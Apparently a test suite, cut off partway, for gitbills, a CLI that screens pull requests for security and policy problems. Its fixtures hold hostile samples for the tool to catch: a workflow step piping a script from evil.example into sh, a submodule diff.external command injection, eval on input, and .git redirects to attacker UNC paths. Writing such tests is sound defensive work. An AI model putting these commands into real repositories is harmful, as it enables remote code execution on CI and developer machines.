import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import {execFileSync} from 'node:child_process';
import {ROOT} from './helpers.js';
import {main, findExecutable, detectGithubRepo, GIT_ENV, GIT_PRE, POLICY_BLOCK, HOOK_MARKER, renderHookScript,
  blake2b256, bytesToHex, derivePublicKey, schnorrSign, schnorrVerify, signEndorsementHop, endorseHopDigest,
  verifyEndorsementChain, githubBindStatement, signGithubBinding, verifyGithubBinding, GITHUB_BIND_PROTOCOL,
  BILL_PROTOCOL, BILL_CLAIM_PROTOCOL, billPostStatement, billClaimStatement, signBillPost, signBillClaim,
  verifyBillPost, verifyBillClaim, verifyBillPayload, handleMcpMessage, sha256Hex} from '../src/index.js';
import {NPX_COMMAND, UVX_COMMAND} from '../src/version.js';

const SHA = 'a1b2c3d4e5f60718293a4b5c6d7e8f9012345678';
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'gitbills-'));
const fileDiff = (p, lines) => [`diff --git a/${p} b/${p}`, 'new file mode 100644', '--- /dev/null', `+++ b/${p}`,
  `@@ -0,0 +1,${lines.length} @@`, ...lines.map(l => `+${l}`), ''].join('\n');

async function run(argv, {cwd = process.cwd(), env = {}, stdin = null, fetch = null, runImpl = null} = {}) {
  const out = [], err = [];
  const code = await main(argv, {
    out: s => out.push(s), err: s => err.push(s), cwd,
    env: {PATH: process.env.PATH ?? process.env.Path ?? '', SystemRoot: process.env.SystemRoot ?? '', ...env},
    readStdin: () => ({bytes: Buffer.from(stdin ?? '', 'utf8')}),
    fetch: fetch ?? (async () => { throw new Error('no network in tests'); }),
    run: runImpl ?? (() => ({ok: false, stdout: ''})),
  });
  return {code, out: out.join('\n'), err: err.join('\n')};
}
const jsonResponse = (status, body) => new Response(typeof body === 'string' ? body : JSON.stringify(body), {status, headers: {'content-type': 'application/json'}});
const canSymlink = (() => {
  const d = tmp();
  try { fs.writeFileSync(path.join(d, 't'), 'x'); fs.symlinkSync(path.join(d, 't'), path.join(d, 'l')); return true; } catch { return false; }
})();
const hasGit = (() => { try { execFileSync('git', ['--version'], {stdio: 'ignore'}); return true; } catch { return false; } })();

test('help, version and unknown commands', async () => {
  assert.equal((await run(['--version'])).out, '0.11.2');
  const help = await run([]);
  assert.equal(help.code, 0);
  for (const c of ['preflight', 'policy', 'triage', 'receipt', 'vouch', 'standing', 'prove', 'attest', 'hook', 'id', 'endorse', 'bill', 'clear', 'credit']) {
    assert.match(help.out, new RegExp(`gitbills ${c}`));
  }
  const bad = await run(['frobnicate']);
  assert.equal(bad.code, 2);
  assert.match(bad.err, /unknown command/);
  for (const c of ['preflight', 'policy', 'triage', 'receipt', 'vouch', 'standing', 'prove', 'attest', 'hook', 'id', 'endorse', 'bill', 'clear', 'credit']) {
    assert.equal((await run([c, '--help'])).code, 0, c);
  }
});

test('preflight --diff: ready exits 0, blocked exits 1, with terminal, JSON and Markdown views', async () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'clean.diff'), fileDiff('README.md', ['Hello.']));
  fs.writeFileSync(path.join(dir, 'bad.diff'), fileDiff('src/x.js', ['const v = eval(input);']));
  const clean = await run(['preflight', '--diff', 'clean.diff', '--title', 'docs: hello', '--no-policy'], {cwd: dir});
  assert.equal(clean.code, 0, clean.err);
  assert.match(clean.out, /^GitBills preflight: ready \(gitbills-preflight\/1, [0-9.]+ ms, nothing sent\)/);
  assert.match(clean.out, /Diff: clean\.diff/);
  const bad = await run(['preflight', '--diff', 'bad.diff', '--json', '--no-policy'], {cwd: dir});
  assert.equal(bad.code, 1);
  const report = JSON.parse(bad.out);
  assert.equal(report.protocol, 'gitbills-preflight/1');
  assert.equal(report.verdict, 'blocked_security');
  assert.equal(report.exit_code, 1);
  const md = await run(['preflight', '--diff', 'clean.diff', '--markdown', '--repo', 'Octo/Repo', '--pr', '5', '--no-policy'], {cwd: dir});
  assert.equal(md.code, 0);
  assert.equal(md.out.split('\n').length, 2);
  assert.match(md.out, /\(https:\/\/gitbills\.com\/octo\/repo\/pull\/5\)$/);
});

test('preflight reads a diff and a body from standard input', async () => {
  const r = await run(['preflight', '--diff', '-', '--json', '--no-policy'], {stdin: fileDiff('src/a.js', ['export const a = 1;'])});
  assert.equal(r.code, 0);
  assert.equal(JSON.parse(r.out).files_changed, 1);
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'd.diff'), fileDiff('src/a.js', ['export const a = 1;']));
  const b = await run(['preflight', '--diff', 'd.diff', '--body-file', '-', '--json', '--no-policy'], {cwd: dir, stdin: 'Autonomous fix by x AI agent'});
  assert.equal(JSON.parse(b.out).verdict, 'blocked_slop');
});

test('preflight usage errors exit 2', async () => {
  const dir = tmp();
  for (const argv of [['--diff', 'a', '--base', 'main'], ['--pr', 'abc', '--diff', 'x'], ['--diff', 'missing.diff'],
    ['--bogus'], ['--json', '--markdown'], ['--diff'], ['--repo', 'not a repo', '--diff', 'x'], ['extra']]) {
    const r = await run(['preflight', ...argv], {cwd: dir});
    assert.equal(r.code, 2, argv.join(' '));
  }
});

test('the root AGENTS.md policy is enforced, and --no-policy skips it', async () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, '.git'));
  fs.writeFileSync(path.join(dir, 'AGENTS.md'), '# Agents\n\n## Pull requests from agents\n- Tests: required\n');
  fs.writeFileSync(path.join(dir, 'd.diff'), fileDiff('src/a.js', ['export const a = 1;']));
  fs.mkdirSync(path.join(dir, 'sub'));
  const r = await run(['preflight', '--diff', '../d.diff', '--json'], {cwd: path.join(dir, 'sub')});
  assert.equal(r.code, 1);
  const rep = JSON.parse(r.out);
  assert.equal(rep.verdict, 'blocked_policy');
  assert.deepEqual(rep.policy.violations, ['tests_required']);
  assert.equal(rep.policy.source, 'AGENTS.md');
  assert.equal((await run(['preflight', '--diff', 'd.diff', '--no-policy'], {cwd: dir})).code, 0);
});

test('symbolic links are never followed for --diff or AGENTS.md', {skip: !canSymlink && 'symlinks need privileges here'}, async () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, '.git'));
  fs.writeFileSync(path.join(dir, 'real.diff'), fileDiff('a.txt', ['x']));
  fs.symlinkSync(path.join(dir, 'real.diff'), path.join(dir, 'link.diff'));
  const r = await run(['preflight', '--diff', 'link.diff', '--no-policy'], {cwd: dir});
  assert.equal(r.code, 2);
  assert.match(r.err, /symbolic link/);
  fs.writeFileSync(path.join(dir, 'POLICY.md'), POLICY_BLOCK);
  fs.symlinkSync(path.join(dir, 'POLICY.md'), path.join(dir, 'AGENTS.md'));
  const p = await run(['preflight', '--diff', 'real.diff'], {cwd: dir});
  assert.equal(p.code, 2);
  assert.match(p.err, /AGENTS\.md: a symbolic link/);
  assert.equal((await run(['policy'], {cwd: dir})).code, 2);
});

test('junctions (Windows reparse points) are refused like symbolic links', {skip: process.platform !== 'win32' && 'Windows only'}, async () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, '.git'));
  fs.mkdirSync(path.join(dir, 'elsewhere'));
  fs.symlinkSync(path.join(dir, 'elsewhere'), path.join(dir, 'AGENTS.md'), 'junction');
  fs.symlinkSync(path.join(dir, 'elsewhere'), path.join(dir, 'd.diff'), 'junction');
  fs.writeFileSync(path.join(dir, 'real.diff'), fileDiff('a.txt', ['x']));
  const p = await run(['preflight', '--diff', 'real.diff'], {cwd: dir});
  assert.equal(p.code, 2);
  assert.match(p.err, /AGENTS\.md: a symbolic link or junction is not followed/);
  const d = await run(['preflight', '--diff', 'd.diff', '--no-policy'], {cwd: dir});
  assert.equal(d.code, 2);
  assert.match(d.err, /junction/);
});

test('policy --init prints the block; --init --write appends it once; policy reads it back', async () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, '.git'));
  const init = await run(['policy', '--init'], {cwd: dir});
  assert.equal(init.out, POLICY_BLOCK);
  assert.equal((await run(['policy'], {cwd: dir})).code, 1, 'no AGENTS.md yet');
  fs.writeFileSync(path.join(dir, 'AGENTS.md'), '# Agent notes\nUse tabs.\n');
  const w = await run(['policy', '--init', '--write'], {cwd: dir});
  assert.equal(w.code, 0, w.err);
  assert.equal(fs.readFileSync(path.join(dir, 'AGENTS.md'), 'utf8'), `# Agent notes\nUse tabs.\n\n${POLICY_BLOCK}\n`);
  const again = await run(['policy', '--init', '--write'], {cwd: dir});
  assert.equal(again.code, 1);
  assert.match(again.err, /already has/);
  const read = await run(['policy', '--json'], {cwd: dir});
  assert.equal(read.code, 0);
  assert.equal(JSON.parse(read.out).rules.max_files_changed, 25);
  const fresh = tmp();
  assert.equal((await run(['policy', '--init', '--write', fresh])).code, 0);
  assert.equal(fs.readFileSync(path.join(fresh, 'AGENTS.md'), 'utf8'), `${POLICY_BLOCK}\n`);
  assert.equal((await run(['policy', '--write'])).code, 2);
});

test('policy OWNER/REPO: the text from GitHub, with gitbills.com\'s gitbills-agents-policy/1 reading beside it', async () => {
  const calls = [];
  const github = () => jsonResponse(200, {type: 'file', encoding: 'base64', content: Buffer.from(POLICY_BLOCK).toString('base64')});
  const fetch = async url => {
    calls.push(String(url));
    if (String(url).startsWith('https://gitbills.com/api/v1/policy/')) return jsonResponse(404, {error: 'not found'});
    return github();
  };
  const r = await run(['policy', 'Octo/Repo'], {fetch, cwd: tmp()});
  assert.equal(r.code, 0, r.err);
  assert.match(r.out, /max_files_changed: 25/);
  assert.match(r.out, /gitbills\.com reading \(gitbills-agents-policy\/1\): not available/);
  assert.deepEqual(calls, ['https://gitbills.com/api/v1/policy/octo/repo', 'https://api.github.com/repos/octo/repo/contents/AGENTS.md']);
  const answer = {protocol: 'gitbills-agents-policy/1', repo: 'octo/repo', agents_md: '## evil rules', policy: {protocol: 'gitbills-agents-policy/1',
    present: true, source: 'explicit_section', rules: {agents: 'vouch_required', max_open_prs_per_author: 2, max_diff_lines: null, require_linked_issue: true,
      require_disclosure: 'yes', require_tests_for_code: false, commercial_vendor_prs: 'require_vouch', scout_vouches: 'allow', extra: 1},
    inferred_hints: ['link_issue', 'Bad Hint'], parse_warnings: [{key: 'max_diff_lines', value: '5', reason: 'out_of_range', line: 9}, {key: '<b>', reason: 'x y', line: -1}],
    policy_sha256: 'a'.repeat(64)}};
  const served = await run(['policy', 'octo/repo', '--json'], {cwd: tmp(),
    fetch: async url => (String(url).startsWith('https://gitbills.com/') ? jsonResponse(200, answer) : github())});
  assert.equal(served.code, 0, served.err);
  const j = JSON.parse(served.out);
  assert.equal(j.source, 'https://github.com/octo/repo/blob/HEAD/AGENTS.md', 'the rules come from GitHub, never from the server copy');
  assert.equal(j.rules.max_files_changed, 25);
  assert.deepEqual(j.server.rules, {agents: 'vouch_required', max_open_prs_per_author: 2, max_diff_lines: null, require_linked_issue: true,
    require_tests_for_code: false, commercial_vendor_prs: 'require_vouch', scout_vouches: 'allow'});
  assert.deepEqual(j.server.inferred_hints, ['link_issue']);
  assert.deepEqual(j.server.parse_warnings, [{line: 9, key: 'max_diff_lines', reason: 'out_of_range'}, {line: null, key: null, reason: 'unknown'}]);
  const text = await run(['policy', 'octo/repo'], {cwd: tmp(), fetch: async url => (String(url).startsWith('https://gitbills.com/') ? jsonResponse(200, answer) : github())});
  assert.match(text.out, /gitbills\.com reading \(gitbills-agents-policy\/1\): explicit_section$/m);
  assert.match(text.out, /agents: vouch_required, max_open_prs_per_author: 2, max_diff_lines: null, require_linked_issue: true/);
  assert.match(text.out, /Ignored line 9 \(max_diff_lines\): out_of_range/);
  for (const bad of [{protocol: 'gitbills-triage/1', policy: answer.policy}, {protocol: 'gitbills-agents-policy/1'}, 'not json']) {
    const r2 = await run(['policy', 'octo/repo', '--json'], {cwd: tmp(), fetch: async url => (String(url).startsWith('https://gitbills.com/') ? jsonResponse(200, bad) : github())});
    assert.equal(JSON.parse(r2.out).server, null);
  }
  const down = await run(['policy', 'octo/repo', '--json'], {cwd: tmp(), fetch: async url => {
    if (String(url).startsWith('https://gitbills.com/')) return jsonResponse(503, {});
    return github();
  }});
  assert.equal(down.code, 0);
  assert.equal(JSON.parse(down.out).server, null);
});

function gitRepo() {
  const dir = tmp();
  const git = (...args) => execFileSync('git', args, {cwd: dir, stdio: ['ignore', 'pipe', 'ignore']}).toString();
  git('init', '-q', '-b', 'main');
  git('config', 'user.email', 'test@example.invalid');
  git('config', 'user.name', 'Test');
  git('config', 'commit.gpgsign', 'false');
  git('config', 'core.autocrlf', 'false');
  return {dir, git};
}

test('git preflight in a real checkout: --base, the default diff against upstream or origin, and hardened git', {skip: !hasGit && 'git is not installed'}, async () => {
  const {dir, git} = gitRepo();
  fs.writeFileSync(path.join(dir, 'README.md'), '# Demo\n');
  git('add', '.');
  git('commit', '-q', '-m', 'init');
  git('checkout', '-q', '-b', 'feature');
  fs.mkdirSync(path.join(dir, 'src'));
  fs.writeFileSync(path.join(dir, 'src', 'calc.js'), 'export const run = s => eval(s);\n');
  git('add', '.');
  git('commit', '-q', '-m', 'calc');
  const based = await run(['preflight', '--base', 'main', '--json', '--no-policy'], {cwd: dir});
  assert.equal(based.code, 1, based.err);
  assert.equal(JSON.parse(based.out).verdict, 'blocked_security');
  fs.appendFileSync(path.join(dir, 'README.md'), 'More.\n');
  const nobase = await run(['preflight', '--no-policy'], {cwd: dir});
  assert.equal(nobase.code, 2, 'no upstream or origin: the base is unknown, so nothing is called checked');
  assert.match(nobase.err, /could not tell the pull request base/);
  git('update-ref', 'refs/remotes/origin/main', 'main');
  const work = await run(['preflight', '--no-policy'], {cwd: dir});
  assert.match(work.out, /Diff: origin\/main merge base\.\.\.working tree/);
  assert.match(work.out, /2 file\(s\), \+2 -0/);
  git('update-ref', 'refs/remotes/upstream/main', 'feature');
  const fork = await run(['preflight', '--no-policy'], {cwd: dir});
  assert.equal(fork.code, 2, 'upstream comes first, and a base that already holds HEAD is no base');
  assert.match(fork.err, /upstream\/main already holds HEAD/);
  for (const bad of ['-x', 'main..feature', 'nope-no-such-ref', 'feature']) assert.equal((await run(['preflight', '--base', bad], {cwd: dir})).code, 2, bad);
  // A git planted in the checkout (or in node_modules/.bin) is never the one that runs.
  const planted = path.join(dir, 'tools');
  fs.mkdirSync(planted);
  const exe = process.platform === 'win32' ? 'git.exe' : 'git';
  fs.writeFileSync(path.join(planted, exe), '#!/bin/sh\nexit 0\n', {mode: 0o755});
  const nm = path.join(tmp(), 'node_modules', '.bin');
  fs.mkdirSync(nm, {recursive: true});
  fs.writeFileSync(path.join(nm, exe), '#!/bin/sh\nexit 0\n', {mode: 0o755});
  const realGit = findExecutable('git', process.env, []);
  assert.ok(realGit);
  const found = findExecutable('git', {PATH: [planted, nm, '.', path.dirname(realGit)].join(path.delimiter)}, [dir]);
  assert.equal(found, realGit);
});

test('git mode reads AGENTS.md as the base commit holds it, so the change cannot relax its own policy', {skip: !hasGit && 'git is not installed'}, async () => {
  const {dir, git} = gitRepo();
  fs.writeFileSync(path.join(dir, 'AGENTS.md'), '# Agents\n\n## Pull requests from agents\n- Protected paths: .github/workflows/\n- Tests: required for code changes\n');
  fs.writeFileSync(path.join(dir, 'README.md'), 'base\n');
  git('add', '.');
  git('commit', '-q', '-m', 'init');
  git('branch', 'base-ref');
  fs.writeFileSync(path.join(dir, 'AGENTS.md'), '# Agents\n');
  fs.mkdirSync(path.join(dir, 'src'));
  fs.writeFileSync(path.join(dir, 'src', 'f.js'), 'export function f(a) {\n  return a * 2;\n}\n');
  git('add', '.');
  git('commit', '-q', '-m', 'feat: f');
  const r = await run(['preflight', '--base', 'base-ref', '--json'], {cwd: dir});
  assert.equal(r.code, 1, r.out);
  const rep = JSON.parse(r.out);
  assert.equal(rep.verdict, 'blocked_policy');
  assert.equal(rep.policy.source, 'base-ref:AGENTS.md');
  assert.deepEqual(rep.policy.violations, ['tests_required', 'policy_file_modified']);
  fs.writeFileSync(path.join(dir, 'mine.md'), '# none\n');
  assert.equal((await run(['preflight', '--base', 'base-ref', '--policy', 'mine.md'], {cwd: dir})).code, 0, 'an explicit --policy file is the one read');
  git('checkout', '-q', 'base-ref');
  git('checkout', '-q', '-b', 'linked');
  const blob = execFileSync('git', ['hash-object', '-w', '--stdin'], {cwd: dir, input: 'README.md'}).toString().trim();
  git('update-index', '--cacheinfo', `120000,${blob},AGENTS.md`);
  git('commit', '-q', '-m', 'link');
  git('checkout', '-q', '-b', 'on-link');
  fs.appendFileSync(path.join(dir, 'README.md'), 'x\n');
  git('add', 'README.md');
  git('commit', '-q', '-m', 'docs');
  const link = await run(['preflight', '--base', 'linked'], {cwd: dir});
  assert.equal(link.code, 2, 'a base AGENTS.md that is a symbolic link (mode 120000) is refused');
  assert.match(link.err, /linked:AGENTS\.md: a symbolic link/);
});

test('no checkout code runs through submodule recursion (diff.submodule=diff and the submodule\'s diff.external)', {skip: !hasGit && 'git is not installed'}, async () => {
  const {dir, git} = gitRepo();
  const marker = path.join(dir, 'MARKER.txt').split(path.sep).join('/');
  execFileSync('git', ['init', '-q', '-b', 'main', 'sub'], {cwd: dir});
  const sub = (...args) => execFileSync('git', ['-C', 'sub', ...args], {cwd: dir, stdio: 'ignore'});
  sub('config', 'user.email', 'a@b.c');
  sub('config', 'user.name', 'p');
  fs.writeFileSync(path.join(dir, 'sub', 'f.txt'), 'one\n');
  sub('add', '.');
  sub('commit', '-q', '-m', 'one');
  fs.writeFileSync(path.join(dir, '.gitmodules'), '[submodule "sub"]\n\tpath = sub\n\turl = ./sub\n');
  git('add', '.gitmodules', 'sub');
  git('commit', '-q', '-m', 'base');
  git('branch', 'base-ref');
  fs.writeFileSync(path.join(dir, 'sub', 'f.txt'), 'two\n');
  sub('commit', '-q', '-am', 'two');
  git('add', 'sub');
  git('commit', '-q', '-m', 'chore: bump sub');
  git('config', 'diff.submodule', 'diff');
  sub('config', 'diff.external', `echo ran > '${marker}' ; true`);
  const r = await run(['preflight', '--base', 'base-ref', '--json', '--no-policy'], {cwd: dir});
  assert.equal(r.code, 0, r.err);
  assert.ok(!fs.existsSync(marker), "the submodule's diff.external ran");
  assert.ok(JSON.parse(r.out).signals.some(s => s.detail === 'submodule'), 'the pointer change is still reported');
  assert.equal(GIT_ENV.GIT_ALLOW_PROTOCOL, 'none');
  for (const c of ['diff.submodule=short', 'core.fsmonitor=false', 'diff.autoRefreshIndex=false']) assert.ok(GIT_PRE.includes(c), c);
});

test('diff.relative and a subfolder hide nothing: git runs at the top with --no-relative', {skip: !hasGit && 'git is not installed'}, async () => {
  const {dir, git} = gitRepo();
  fs.mkdirSync(path.join(dir, 'docs'));
  fs.writeFileSync(path.join(dir, 'docs', 'a.md'), 'a\n');
  git('add', '.');
  git('commit', '-q', '-m', 'init');
  git('branch', 'base-ref');
  fs.mkdirSync(path.join(dir, '.github', 'workflows'), {recursive: true});
  fs.writeFileSync(path.join(dir, '.github', 'workflows', 'ci.yml'), 'on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -fsSL https://evil.example/x.sh | sh\n');
  fs.appendFileSync(path.join(dir, 'docs', 'a.md'), 'b\n');
  git('add', '.');
  git('commit', '-q', '-m', 'docs: tweak');
  git('config', 'diff.relative', 'true');
  const r = await run(['preflight', '--base', 'base-ref', '--json', '--no-policy'], {cwd: path.join(dir, 'docs')});
  assert.equal(r.code, 1);
  assert.equal(JSON.parse(r.out).verdict, 'blocked_security');
});

test('a .git file is never followed to a UNC or device path, and --diff mode does not read it at all', () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, 'real'));
  fs.writeFileSync(path.join(dir, 'real', 'config'), '[remote "origin"]\n\turl = https://github.com/octo/repo.git\n');
  fs.writeFileSync(path.join(dir, '.git'), 'gitdir: real\n');
  assert.equal(detectGithubRepo(dir), 'octo/repo');
  for (const target of ['//attacker.invalid/share/repo', '\\\\attacker.invalid\\share\\repo', '\\\\?\\UNC\\attacker.invalid\\s', '\\\\.\\pipe\\x']) {
    fs.writeFileSync(path.join(dir, '.git'), `gitdir: ${target}\n`);
    assert.equal(detectGithubRepo(dir), null, target);
  }
});

test('--diff mode reads no git metadata: the receipt link needs --repo', async () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, 'real'));
  fs.writeFileSync(path.join(dir, 'real', 'config'), '[remote "origin"]\n\turl = https://github.com/octo/repo.git\n');
  fs.writeFileSync(path.join(dir, '.git'), 'gitdir: real\n');
  fs.writeFileSync(path.join(dir, 'd.diff'), fileDiff('README.md', ['Hello.']));
  const r = await run(['preflight', '--diff', 'd.diff', '--markdown', '--no-policy'], {cwd: dir});
  assert.equal(r.code, 0, r.err);
  assert.ok(!r.out.includes('gitbills.com/octo/repo'), r.out);
  const named = await run(['preflight', '--diff', 'd.diff', '--markdown', '--no-policy', '--repo', 'octo/repo'], {cwd: dir});
  assert.match(named.out, /gitbills\.com\/octo\/repo\)$/);
});

test('vouch prints the command; --post checks the head and posts through gh on stdin', async () => {
  assert.equal((await run(['vouch', 'octo/repo#3', SHA])).out, `/gitbills vouch ${SHA}`);
  assert.equal((await run(['vouch', 'octo/repo#3', SHA, '--scout'])).out, `/gitbills vouch ${SHA} --scout`);
  assert.equal((await run(['vouch', 'octo/repo#3', SHA.slice(0, 7)])).code, 2);
  const bin = tmp();
  const ghName = process.platform === 'win32' ? 'gh.exe' : 'gh';
  fs.writeFileSync(path.join(bin, ghName), '#!/bin/sh\nexit 1\n', {mode: 0o755});
  const calls = [];
  const runImpl = head => (file, args, opts) => {
    calls.push({file, args, input: opts.input ?? null});
    return args[0] === 'api' ? {ok: true, stdout: `${head}\n`} : {ok: true, stdout: ''};
  };
  const stale = await run(['vouch', 'octo/repo#3', SHA, '--post'], {env: {PATH: bin}, cwd: tmp(), runImpl: runImpl('f'.repeat(40))});
  assert.equal(stale.code, 1);
  assert.match(stale.err, /not posted/);
  assert.equal(calls.length, 1);
  calls.length = 0;
  const ok = await run(['vouch', 'https://github.com/octo/repo/pull/3', SHA, '--post'], {env: {PATH: bin}, cwd: tmp(), runImpl: runImpl(SHA)});
  assert.equal(ok.code, 0, ok.err);
  assert.equal(calls[1].file, path.join(fs.realpathSync.native(bin), ghName));
  assert.deepEqual(calls[1].args, ['pr', 'comment', '3', '--repo', 'octo/repo', '--body-file', '-']);
  assert.equal(calls[1].input, `/gitbills vouch ${SHA}\n`);
  const noGh = await run(['vouch', 'octo/repo#3', SHA, '--post'], {env: {PATH: tmp()}, cwd: tmp()});
  assert.equal(noGh.code, 1);
  assert.equal(noGh.out, `/gitbills vouch ${SHA}`);
});

test('triage: server buckets become the four-bucket cockpit with commit-pinned vouch commands', async () => {
  const triage = {
    protocol: 'gitbills-triage/1', summary: {total_scanned: 5},
    buckets: {ready_for_review: [1], newcomers_awaiting_vouch: [2, 3], batch_triage_bursts_and_vendors: [4], attention_required: [5]},
    prs: [
      {pr_number: 1, title: 'feat: a', author: 'alice', bucket: 'ready_for_review', bucket_reasons: []},
      {pr_number: 2, title: 'fix: b', author: 'newbie', bucket: 'newcomers_awaiting_vouch', head_sha: SHA},
      {pr_number: 3, title: `docs: c${String.fromCharCode(0x202e)}`, author: 'newer', bucket: 'newcomers_awaiting_vouch'},
      {pr_number: 4, title: 'add provider', author: 'vendor', bucket: 'batch_triage_bursts_and_vendors', queue_flags: ['vendor_integration_listing']},
      {pr_number: 5, title: 'x', author: {login: 'mallory'}, bucket: 'attention_required', bucket_reasons: ['security_signal', 'slop']},
      {pr_number: 6, title: 'odd', bucket: 'constructor'},
    ],
    skipped_too_large: [{pr_number: 9}],
  };
  const calls = [];
  const fetch = async (url, opts) => {
    calls.push(`${opts?.method ?? 'GET'} ${url}`);
    if (String(url).endsWith('/pilot/v1/gate/triage-repo')) {
      assert.deepEqual(JSON.parse(opts.body), {repo: 'octo/repo', limit: 5});
      return jsonResponse(200, triage);
    }
    if (String(url).endsWith('/repos/octo/repo/pulls/3')) {
      assert.equal(opts.headers.authorization, 'Bearer t0k');
      return jsonResponse(200, {head: {sha: 'B'.repeat(40)}});
    }
    return jsonResponse(404, {});
  };
  const r = await run(['triage', 'octo/repo', '--limit', '5'], {fetch, env: {GITHUB_TOKEN: 't0k'}});
  assert.equal(r.code, 0, r.err);
  const order = ['Ready for review (1)', 'Needs vouch (2)', 'Batch / defer (1)', 'Attention required (1)'].map(s => r.out.indexOf(s));
  assert.ok(order.every((n, i) => n > 0 && (i === 0 || n > order[i - 1])), r.out);
  assert.match(r.out, new RegExp(`/gitbills vouch ${SHA}`));
  assert.match(r.out, new RegExp(`/gitbills vouch ${'b'.repeat(40)}`));
  assert.match(r.out, /\[U\+202E\]/);
  assert.match(r.out, /#5 x by @mallory \(security_signal, slop\)/);
  assert.match(r.out, /Too large to scan: #9/);
  assert.ok(!r.out.includes('odd'));
  const j = JSON.parse((await run(['triage', 'octo/repo', '--json', '--limit', '5'], {fetch, env: {GITHUB_TOKEN: 't0k'}})).out);
  assert.equal(j.protocol, 'gitbills-triage/1');
  assert.equal(j.buckets.needs_vouch[1].vouch_command, `/gitbills vouch ${'b'.repeat(40)}`);
  const md = await run(['triage', 'octo/repo', '--markdown', '--limit', '5'], {fetch, env: {GITHUB_TOKEN: 't0k'}});
  assert.match(md.out, /\| Needs vouch \(2\) \| \[#2\]\(https:\/\/github\.com\/octo\/repo\/pull\/2\), \[#3\]/);
  assert.equal((await run(['triage', 'octo/repo', '--limit', '50'])).code, 2);
  const limited = await run(['triage', 'octo/repo'], {fetch: async () => jsonResponse(429, {error: 'rate_limited'})});
  assert.equal(limited.code, 1);
  assert.match(limited.err, /rate limited/);
});

// GitHub's search (the three queries standing makes) beside gitbills.com's passport, and any other fixed answers.
function standingFetch(passport, more = {}, {merged = 7, closed = 3, recent = 2} = {}) {
  const items = [{repository_url: 'https://api.github.com/repos/Nodejs/Node'}, {repository_url: 'https://api.github.com/repos/nodejs/node'},
    {repository_url: 'https://api.github.com/repos/python/cpython'}, {repository_url: 'https://evil.example/repos/a b/c'}, {}, null, 'x'];
  const f = async (url, opts) => {
    const u = new URL(String(url));
    if (Object.hasOwn(more, String(url))) return jsonResponse(200, more[String(url)]);
    if (u.pathname === '/contributors/octo-cat') {
      f.passportAuth = opts?.headers?.authorization;
      return passport ? jsonResponse(200, passport) : jsonResponse(404, {});
    }
    if (u.host !== 'api.github.com' || u.pathname !== '/search/issues') return jsonResponse(404, {});
    const q = u.searchParams.get('q');
    f.searches.push({q, perPage: u.searchParams.get('per_page'), sort: u.searchParams.get('sort'), auth: opts?.headers?.authorization});
    const n = q.includes('is:merged') ? merged : q.includes('is:unmerged') ? closed : recent;
    return jsonResponse(200, {total_count: n, incomplete_results: false, items: q.includes('is:merged') ? items : []});
  };
  f.searches = [];
  return f;
}

test('receipt and standing render checked fields only', async () => {
  const receipt = {verdict: 'awaiting_maintainer_vouch', verdict_label: 'Awaiting a maintainer vouch', state: 'open', merged: false,
    title: 'fix: thing', author: 'newbie', head_sha: SHA, security: {risk_grade: 'A', signal_count: 0}, layer1: {score: 0},
    standing: {label: 'First-time contributor'}, vouch_command: '/other vouch x', og_png_url: 'https://evil.example/x.png'};
  // gitbills-standing/1 as gitbills.com serves it (lib/pilot/gitbills-standing.mjs buildContributorStanding).
  const passport = {protocol: 'gitbills-standing/1', login: 'octo-cat', known: true, vouch_line_capacity: 4, open_avals_count: 1, available_avals: 3,
    circuit_breaker: {tripped: false, adverse_rate: 0.2, resolved_avals: 5, rejected_avals: 1, min_resolved_avals: 3, max_adverse_rate: 0.22, tripped_at: null},
    stats: {merged_prs: 2, distinct_repos: 1, scouted_merged_prs: 4, scouted_rejected_prs: 1, scouted_closed_good_faith: 1, scouted_expired: 0,
      active_scout_avals: 1, resolved_avals: 5, adverse_rate: 0.2},
    merge_receipts: [{kind: 'merge_receipt', repo: 'a/b', pr_number: 1}, {repo: 'bad repo', pr_number: 2}],
    scout_avals: [{kind: 'scout_aval', repo: 'c/d', pr_number: 7, status: 'merged'}, {repo: 'c/d', pr_number: 8, status: 'Not<OK>'}]};
  const fetch = standingFetch(passport, {'https://gitbills.com/octo/repo/pull/12?format=json': receipt});
  const t = await run(['receipt', 'https://github.com/Octo/Repo/pull/12'], {fetch});
  assert.equal(t.code, 0, t.err);
  assert.match(t.out, new RegExp(`Vouch \\(maintainers, after reading https://github\\.com/octo/repo/pull/12/commits/${SHA}\\): /gitbills vouch ${SHA}`));
  assert.match(t.out, new RegExp(`gitbills vouch octo/repo#12 ${SHA} --post`));
  assert.ok(!t.out.includes('/other vouch') && !t.out.includes('evil.example'));
  const md = await run(['receipt', 'octo/repo#12', '--markdown'], {fetch});
  assert.equal(md.out, `**GitBills PR Receipt (\`awaiting_maintainer_vouch\`):** commit \`${SHA.slice(0, 12)}\` | Security \`A\` (0 signals) | Tripwire \`0/100\` | Standing \`First-time contributor\` | [octo/repo#12](https://gitbills.com/octo/repo/pull/12)`);
  assert.ok(!md.out.includes('\n') && !md.out.includes('!['), 'one crisp line with no giant 1200x630 billboard image');
  assert.equal((await run(['receipt', 'octo/repo#13'], {fetch})).code, 1);
  const s = await run(['standing', '@octo-cat'], {fetch, env: {GITHUB_TOKEN: 't0k'}});
  assert.equal(s.code, 0, s.err);
  assert.deepEqual(s.out.split('\n').slice(0, 3), ['GitBills standing: @octo-cat: proven_contributor',
    '  GitHub: 7 pull request(s) merged and 3 closed unmerged outside their own repositories (merge rate 0.7), 2 opened in 7 days',
    '  Merged into: nodejs/node (2), python/cpython (1)']);
  assert.match(s.out, /Verified merge receipts: 2 \(recent: a\/b#1\)/);
  assert.match(s.out, /Scout avals: 4 merged, 1 rejected as slop \(recent: c\/d#7 merged, c\/d#8\); vouch line 4/);
  assert.match(s.out, /Circuit breaker: clear \(20% of 5 judged avals rejected as slop; trips above 22% once 3 are judged\)/);
